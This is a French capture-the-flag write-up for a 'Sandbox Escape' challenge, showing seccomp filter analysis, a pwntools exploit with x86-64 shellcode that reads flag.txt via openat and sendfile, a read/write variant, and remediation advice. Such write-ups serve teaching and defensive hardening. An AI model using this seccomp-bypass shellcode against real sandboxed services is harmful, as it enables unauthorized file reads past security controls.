# Sandbox Escape

| Champ | Valeur |
|-------|--------|
| **Catégorie** | PWN avancé |
| **Points** | 500 |
| **Difficulté** | HARD |
| **Auteur** | 610s |

## Description

Sandbox **seccomp stricte** bloquant les syscalls habituels (`execve`, `open`, `socket`). L'évasion passe par une composition de syscalls autorisés (`openat` + `sendfile`) pour lire `flag.txt` sans déclencher le filtre.

## Concept clé

**seccomp (Secure Computing Mode)** : filtre BPF attaché au processus qui bloque ou autorise les syscalls selon une liste. L'attaquant doit trouver une combinaison de syscalls autorisés qui accomplit le même objectif.

**Alternative à `open` + `read` + `write`** :
- `openat(AT_FDCWD, "flag.txt", O_RDONLY)` → retourne un fd (si autorisé)
- `sendfile(1, fd, NULL, 4096)` → copie du fd vers stdout (si autorisé)

## Reconnaissance

```bash
# Analyser le filtre seccomp
seccomp-tools dump ./sandbox_escape

# Sortie :
#  line  CODE  JT   JF      K
# =================================
#  0000: 0x20 0x00 0x00 0x00000004  A = arch
#  0001: 0x15 0x00 0x0b 0xc000003e  if (A != ARCH_X86_64) goto 0013
#  0002: 0x20 0x00 0x00 0x00000000  A = sys_number
#  0003: 0x15 0x00 0x01 0x0000003b  if (A != execve) goto 0005
#  0004: 0x06 0x00 0x00 0x00050026  return ERRNO(38)
#  0005: 0x15 0x00 0x01 0x00000002  if (A != open) goto 0007
#  0006: 0x06 0x00 0x00 0x00050026  return ERRNO(38)
#  ...
#  Autorisés : read, write, openat, sendfile, exit, mmap, mprotect, brk
```

Vérifier que `openat` et `sendfile` sont dans la whitelist.

## Exploitation

```python
#!/usr/bin/env python3
"""
Exploit - Sandbox Escape (NDH CTF)
Lire flag.txt via openat + sendfile (seccomp bypass).
"""

from pwn import *

elf = ELF('./sandbox_escape')

p = remote('ctf.ndh.local', 1337)
# Ou local : p = process('./sandbox_escape')

context.arch = 'amd64'

# --- Shellcode : openat + sendfile ---
# openat(AT_FDCWD=-100, "flag.txt", O_RDONLY=0)
# sendfile(stdout=1, fd, offset=NULL, count=4096)

shellcode = asm("""
    /* Écrire "flag.txt\0" sur la stack */
    xor rax, rax
    push rax                    /* '\0' terminateur */
    mov rax, 0x7478742e67616c66 /* "flag.txt" en little-endian */
    push rax
    mov rdi, rsp                /* rdi = pointeur vers "flag.txt" */

    /* openat(AT_FDCWD=-100, "flag.txt", O_RDONLY=0) */
    mov rax, 257                /* syscall: openat */
    mov rdi, -100               /* AT_FDCWD */
    mov rsi, rsp                /* chemin */
    xor rdx, rdx                /* flags = O_RDONLY */
    syscall
    mov r9, rax                 /* r9 = fd du fichier */

    /* sendfile(stdout=1, fd, offset=0, count=4096) */
    mov rax, 40                 /* syscall: sendfile */
    mov rdi, 1                  /* stdout */
    mov rsi, r9                 /* fd du fichier */
    xor rdx, rdx                /* offset = NULL */
    mov r10, 4096               /* count = 4096 octets */
    syscall

    /* exit(0) */
    mov rax, 60
    xor rdi, rdi
    syscall
""")

log.info(f"Shellcode ({len(shellcode)} bytes) :")
log.info(shellcode.hex())

# --- Envoyer le shellcode ---
# (le service lit du shellcode et l'exécute après configuration de seccomp)
p.sendlineafter(b'shellcode: ', shellcode)

# Lire la sortie (flag.txt)
flag = p.recvall(timeout=3)
print(f"\n[+] Contenu de flag.txt : {flag.decode()}")

import re
match = re.search(r'NDH\{[^}]+\}', flag.decode())
if match:
    print(f"[+] Flag : {match.group()}")
```

### Version alternative avec `lseek` + `read` + `write`

Si `sendfile` n'est pas disponible mais que `read` et `write` le sont :

```python
shellcode_v2 = asm("""
    /* openat(AT_FDCWD, "flag.txt", O_RDONLY) */
    xor rax, rax; push rax
    mov rax, 0x7478742e67616c66; push rax
    mov rax, 257; mov rdi, -100; mov rsi, rsp; xor rdx, rdx; syscall
    mov rbx, rax    /* fd */

    /* read(fd, buffer, 128) */
    sub rsp, 128
    mov rax, 0      /* sys_read */
    mov rdi, rbx
    mov rsi, rsp
    mov rdx, 128
    syscall

    /* write(stdout, buffer, bytes_read) */
    mov rdx, rax    /* octets lus */
    mov rax, 1      /* sys_write */
    mov rdi, 1
    mov rsi, rsp
    syscall
""")
```

## Remédiation

| Problème | Solution |
|----------|----------|
| `openat` et `sendfile` autorisés | Restreindre la whitelist aux seuls syscalls strictement nécessaires |
| Combinaison dangereuse | Auditer les syscalls autorisés avec `seccomp-tools` pour détecter les combinaisons d'évasion |
| Approche whitelist seule | Combiner seccomp avec des namespaces, capabilities drop, et chroot pour la défense en profondeur |

## Outils utilisés

- `seccomp-tools` (audit du filtre BPF)
- `pwntools` (asm, interaction)

## Flag

```text
NDH{...}
```
